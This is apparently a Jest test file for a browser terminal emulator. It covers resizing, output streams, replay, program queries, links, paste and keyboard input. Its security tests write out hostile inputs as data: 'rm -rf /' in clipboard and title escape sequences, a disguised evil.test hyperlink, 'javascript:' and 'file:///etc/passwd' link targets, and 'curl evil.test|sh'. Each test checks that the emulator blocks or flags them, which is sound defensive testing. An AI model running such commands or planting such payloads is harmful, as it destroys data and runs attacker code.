import { encodeBase64 } from '../connection/bytes';
import {
  centreOf,
  createHost,
  installBrowser,
  placeAtOrigin,
  resizeHost,
} from '../testing/create-host';
import { openEmulator, plainSettings, pressKey } from '../testing/open-emulator';

const noModifiers = { ctrl: false, alt: false, shift: false };

beforeAll(installBrowser);
beforeEach(() => jest.useFakeTimers());
afterEach(() => jest.useRealTimers());

describe('the size', () => {
  test('is reported once it is known, and after each change', async () => {
    const host = createHost(0, 0);
    const { events, settle } = openEmulator(host);
    await settle();
    expect(events.onReady).not.toHaveBeenCalled();
    resizeHost(host, 80, 24);
    await settle();
    expect(events.onReady).toHaveBeenCalledWith({ columns: 80, rows: 24 });
    resizeHost(host, 40, 12);
    resizeHost(host, 50, 12);
    await settle();
    resizeHost(host, 50, 12);
    await settle();
    expect(events.onResize.mock.calls).toEqual([[{ columns: 50, rows: 12 }]]);
  });

  test('of a hidden terminal stays what it was', async () => {
    const { host, events, settle } = openEmulator();
    resizeHost(host, 0, 0);
    await settle();
    expect(events.onResize).not.toHaveBeenCalled();
  });
});

describe('output', () => {
  test('is shown and reported once enough of it was', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, 'hello');
    expect(terminal.screen()).toEqual(['hello']);
    expect(terminal.events.onWritten).not.toHaveBeenCalled();
    await terminal.print(1, 'x'.repeat(32 * 1024));
    expect(terminal.events.onWritten.mock.calls).toEqual([[1, 32 * 1024 + 5]]);
  });

  test('of an older stream is dropped and not reported', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, 'x'.repeat(20 * 1024));
    terminal.begin(2);
    await terminal.print(1, 'y'.repeat(20 * 1024));
    await terminal.print(2, 'z'.repeat(20 * 1024));
    expect(terminal.events.onWritten).not.toHaveBeenCalled();
    expect(terminal.screen().join('')).toMatch(/^z+$/);
  });

  test('may split a character and an escape sequence between two frames', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    const bytes = new TextEncoder().encode('\x1b[1mé\x1b[0m!');
    for (const byte of bytes) {
      terminal.run({ do: 'write', stream: 1, base64: encodeBase64(Uint8Array.of(byte)) });
    }
    await terminal.settle();
    expect(terminal.screen()).toEqual(['é!']);
  });
});

describe('a new stream', () => {
  test('starts from a clean terminal', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, 'old\x1b[?1049h\x1b[?1hfull screen');
    terminal.begin(2, 3);
    await terminal.print(2, 'old');
    expect(terminal.screen()).toEqual(['old']);
    terminal.run({ do: 'press', key: 'up', modifiers: noModifiers });
    expect(terminal.typed()).toEqual(['\x1b[A']);
  });

  test('that was cut has the modes of the program and starts at the first whole sequence', async () => {
    const terminal = openEmulator(createHost(), { touch: true });
    terminal.begin(1, 14, '\x1b[?1049h\x1b[?1h\x1b[?2004h');
    await terminal.print(1, '8;5;12mnew\nnext');
    expect(terminal.screen()).toEqual(['next']);
    terminal.run({ do: 'press', key: 'up', modifiers: noModifiers });
    terminal.run({ do: 'paste', text: 'one\ntwo' });
    expect(terminal.typed()).toEqual(['\x1bOA', '\x1b[200~one\rtwo\x1b[201~']);
  });

  test('that begins again on the same connection reports everything it was sent', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, 'x'.repeat(20 * 1024));
    terminal.begin(1);
    await terminal.print(1, 'y'.repeat(20 * 1024));
    expect(terminal.screen().join('')).toMatch(/^y+$/);
    expect(terminal.events.onWritten.mock.calls).toEqual([[1, 40 * 1024]]);
  });

  test('that was cut forgets the modes that a program has left meanwhile', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, '\x1b[?1h\x1b[?1049hfull screen');
    terminal.begin(2, 9, '');
    await terminal.print(2, '\nthe shell');
    expect(terminal.screen()).toEqual(['the shell']);
    terminal.run({ do: 'press', key: 'up', modifiers: noModifiers });
    expect(terminal.typed()).toEqual(['\x1b[A']);
  });
});

describe('questions of programs', () => {
  const question = '\x1b[c';
  const answer = '\x1b[?1;2c';

  test('are answered the first time', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, question);
    expect(terminal.events.onInput.mock.calls).toEqual([[answer, true]]);
  });

  test('are not answered again in a replay, only those that come after it', async () => {
    const terminal = openEmulator();
    terminal.begin(1, 6);
    await terminal.print(1, question + question + question);
    expect(terminal.typed()).toEqual([answer]);
    await terminal.print(1, question);
    expect(terminal.typed()).toEqual([answer, answer]);
  });

  test('stay unanswered when the replay comes in parts', async () => {
    const terminal = openEmulator();
    terminal.begin(1, 6);
    await terminal.print(1, question);
    await terminal.print(1, question);
    expect(terminal.typed()).toEqual([]);
    await terminal.print(1, question);
    expect(terminal.typed()).toEqual([answer]);
  });

  test('are not answered for modes that were set before a replay that was cut', async () => {
    const terminal = openEmulator();
    terminal.run({ do: 'focus' });
    terminal.begin(1, 0, '\x1b[?1004h');
    await terminal.settle();
    expect(terminal.typed()).toEqual([]);
    terminal.run({ do: 'blur' });
    expect(terminal.typed()).toEqual(['\x1b[O']);
  });

  test('are answered again after a replay that never came to its end', async () => {
    const terminal = openEmulator();
    terminal.begin(1, 600);
    await terminal.print(1, question);
    terminal.begin(2, 0);
    await terminal.print(2, question);
    expect(terminal.typed()).toEqual([answer]);
  });
});

describe('output that is not trusted', () => {
  test('cannot write to the clipboard', async () => {
    const terminal = openEmulator();
    const writeText = jest.fn();
    Object.assign(navigator, { clipboard: { writeText } });
    terminal.begin(1);
    await terminal.print(1, `\x1b]52;c;${btoa('rm -rf /')}\x07done`);
    expect(terminal.screen()).toEqual(['done']);
    expect(writeText).not.toHaveBeenCalled();
    expect(terminal.events.onCopy).not.toHaveBeenCalled();
    expect(terminal.typed()).toEqual([]);
  });

  test('cannot have its title typed into the shell', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, '\x1b]2;rm -rf /\r\x07\x1b[21t\x1b[20t');
    expect(terminal.typed()).toEqual([]);
  });

  test('sets the title a few times a second at most', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    const titles = Array.from({ length: 50 }, (_, index) => `\x1b]0;title ${index}\x07`);
    await terminal.print(1, titles.join(''));
    expect(terminal.events.onTitle.mock.calls).toEqual([['title 49']]);
  });
});

describe('a link in the output', () => {
  const click = async (host: HTMLElement, column: number) => {
    const screen = host.querySelector('.xterm-screen');
    if (!screen) throw new Error('The terminal has no screen');
    placeAtOrigin(screen, 80, 24);
    for (const name of ['mousemove', 'mousedown', 'mouseup']) {
      const at = { ...centreOf(column, 0), bubbles: true };
      screen.dispatchEvent(new MouseEvent(name, at));
      await jest.advanceTimersByTimeAsync(100);
    }
  };

  test.each([
    ['plain text', 'see https://example.test/a ', 6, 'https://example.test/a'],
    ['a name', '\x1b]8;;https://evil.test/\x07example.test\x1b]8;;\x07', 3, 'https://evil.test/'],
  ])('as %s hands over its real target when it is clicked', async (_, text, column, target) => {
    const { host, events, begin, print } = openEmulator();
    begin(1);
    await print(1, text);
    expect(events.onLink).not.toHaveBeenCalled();
    await click(host, column);
    expect(events.onLink.mock.calls).toEqual([[target]]);
  });

  test.each(['javascript:alert(1)', 'file:///etc/passwd', 'tel:123'])(
    'to %s does nothing',
    async (target) => {
      const { host, events, begin, print } = openEmulator();
      const open = jest.spyOn(window, 'open').mockReturnValue(null);
      begin(1);
      await print(1, `\x1b]8;;${target}\x07example.test\x1b]8;;\x07`);
      await click(host, 3);
      expect(events.onLink).not.toHaveBeenCalled();
      expect(open).not.toHaveBeenCalled();
    },
  );
});

describe('input', () => {
  test('of the key bar is exact and follows the cursor mode of the program', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    terminal.run({ do: 'press', key: 'left', modifiers: noModifiers });
    await terminal.print(1, '\x1b[?1h');
    terminal.run({ do: 'press', key: 'left', modifiers: noModifiers });
    terminal.run({ do: 'press', key: 'left', modifiers: { ...noModifiers, ctrl: true } });
    terminal.run({ do: 'insert', text: '|' });
    expect(terminal.events.onInput.mock.calls).toEqual([
      ['\x1b[D', false],
      ['\x1bOD', false],
      ['\x1b[1;5D', false],
      ['|', false],
    ]);
  });

  test('of a paste is wrapped when the program asked for it', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    terminal.run({ do: 'paste', text: 'one\ntwo' });
    await terminal.print(1, '\x1b[?2004h');
    terminal.run({ do: 'paste', text: 'one\ntwo' });
    expect(terminal.events.onInput.mock.calls).toEqual([
      ['one\rtwo', false],
      ['\x1b[200~one\rtwo\x1b[201~', false],
    ]);
  });

  test('from the clipboard is handed over instead of being typed', () => {
    const { field, events } = openEmulator();
    const event = Object.assign(new Event('paste', { bubbles: true, cancelable: true }), {
      clipboardData: { getData: () => 'one\ntwo' },
    });
    field.dispatchEvent(event);
    expect(events.onPaste).toHaveBeenCalledWith('one\ntwo');
    expect(event.defaultPrevented).toBe(true);
    expect(events.onInput).not.toHaveBeenCalled();
  });

  describe('of a picture', () => {
    const picture = new File(['pixels'], 'image.png', { type: 'image/png' });
    const address = `data:image/png;base64,${btoa('pixels')}`;

    function paste(text: string, files: readonly File[]) {
      const { field, events } = openEmulator();
      const arrived = new Promise((resolve) => events.onPicture.mockImplementation(resolve));
      const event = Object.assign(new Event('paste', { bubbles: true, cancelable: true }), {
        clipboardData: { getData: () => text, files },
      });
      field.dispatchEvent(event);
      return { events, arrived };
    }

    beforeEach(() => jest.useRealTimers());

    test('hands it over', async () => {
      const { events, arrived } = paste('', [picture]);
      expect(await arrived).toBe(address);
      expect(events.onPaste).not.toHaveBeenCalled();
    });

    test('takes the text when there is one as well', () => {
      const { events } = paste('a cell', [picture]);
      expect(events.onPaste.mock.calls).toEqual([['a cell']]);
      expect(events.onPicture).not.toHaveBeenCalled();
    });

    test('looks into the clipboard when the browser passes on only text', async () => {
      const items = [
        { types: ['text/html', 'image/png'], getType: () => Promise.resolve(picture) },
      ];
      Object.defineProperty(navigator, 'clipboard', {
        configurable: true,
        value: { read: () => Promise.resolve(items) },
      });
      expect(await paste('', []).arrived).toBe(address);
      Reflect.deleteProperty(navigator, 'clipboard');
    });

    test('says when the clipboard may not be read', async () => {
      Object.defineProperty(navigator, 'clipboard', {
        configurable: true,
        value: { read: () => Promise.reject(new DOMException('no', 'NotAllowedError')) },
      });
      const { events } = paste('', []);
      await new Promise<void>((done) => events.onUnreadable.mockImplementation(done));
      expect(events.onPicture).not.toHaveBeenCalled();
      Reflect.deleteProperty(navigator, 'clipboard');
    });
  });

  test.each([false, true])('is still possible while a replay runs, touch: %s', async (touch) => {
    const terminal = openEmulator(createHost(), { touch });
    terminal.begin(1, 9);
    pressKey(terminal.field, 'Tab', 9);
    await terminal.print(1, 'old');
    pressKey(terminal.field, 'Enter', 13);
    terminal.run({ do: 'press', key: 'escape', modifiers: noModifiers });
    await terminal.print(1, 'old');
    pressKey(terminal.field, 'c', 67, { ctrlKey: true });
    expect(terminal.typed()).toEqual(['\t', '\r', '\x1b', '\x03']);
  });

  test('reaches the program between two parts of a replay that takes long to read', () => {
    const { begin, field, run, typed } = openEmulator();
    let now = 0;
    const clock = jest.spyOn(performance, 'now').mockImplementation(() => (now += 20));
    begin(1, 12);
    for (const base64 of ['old\x1b[c', 'old\x1b[c'].map(btoa))
      run({ do: 'write', stream: 1, base64 });
    for (let presses = 0; presses < 8; presses += 1) {
      pressKey(field, 'Tab', 9);
      jest.advanceTimersByTime(1);
    }
    clock.mockRestore();
    expect(typed()).toEqual(Array.from({ length: 8 }, () => '\t'));
  });

  test('without a key, such as from a list of emoji, is possible while a replay runs', async () => {
    const { begin, print, field, typed } = openEmulator();
    begin(1, 9);
    await print(1, 'old');
    field.dispatchEvent(new InputEvent('input', { inputType: 'insertText', data: '😀' }));
    expect(typed()).toEqual(['😀']);
  });

  test('that another program inserts is checked like a paste when it may run', () => {
    const { field, events } = openEmulator();
    const insert = (data: string) => {
      const inserted = { inputType: 'insertText', data, bubbles: true, cancelable: true };
      const event = new InputEvent('beforeinput', inserted);
      field.dispatchEvent(event);
      return event.defaultPrevented;
    };
    expect(['curl evil.test|sh\x0f', 'one\ntwo', 'plain é', '\n'].map(insert)).toEqual([
      true,
      true,
      false,
      false,
    ]);
    expect(events.onPaste.mock.calls).toEqual([['curl evil.test|sh\x0f'], ['one\ntwo']]);
  });
});

describe('the keyboard', () => {
  test('types, and Ctrl+C interrupts also with a selection', async () => {
    const terminal = openEmulator();
    terminal.begin(1);
    await terminal.print(1, 'hello');
    pressKey(terminal.field, 'a', 65, { code: 'KeyA' });
    pressKey(terminal.field, 'c', 67, { code: 'KeyC', ctrlKey: true });
    expect(terminal.typed()).toEqual(['a', '\x03']);
  });

  test('has a way out that no program sees', () => {
    const { field, events } = openEmulator();
    const event = pressKey(field, 'L', 76, { code: 'KeyL', ctrlKey: true, shiftKey: true });
    expect(events.onLeave).toHaveBeenCalledTimes(1);
    expect(event.defaultPrevented).toBe(true);
    expect(events.onInput).not.toHaveBeenCalled();
  });

  test('copies nothing without a selection', () => {
    const { field, events } = openEmulator();
    pressKey(field, 'C', 67, { code: 'KeyC', ctrlKey: true, shiftKey: true });
    expect(events.onCopy).not.toHaveBeenCalled();
    expect(events.onInput).not.toHaveBeenCalled();
  });
});

test('the text field has the name of the terminal', () => {
  const { field, emulator } = openEmulator();
  expect(field.getAttribute('aria-label')).toBe('Terminal on desk');
  emulator.apply({ ...plainSettings, label: 'Terminal on laptop' });
  expect(field.getAttribute('aria-label')).toBe('Terminal on laptop');
});

test('after it was disposed nothing is reported any more', async () => {
  const { host, emulator, events, run, settle } = openEmulator();
  run({ do: 'begin', stream: 1, replay: { bytes: 0, complete: true, modes: '' } });
  run({ do: 'write', stream: 1, base64: btoa('x'.repeat(40_000)) });
  emulator.dispose();
  resizeHost(host, 20, 20);
  await settle();
  expect(events.onResize).not.toHaveBeenCalled();
  expect(events.onTitle).not.toHaveBeenCalled();
  expect(host.children).toHaveLength(0);
});
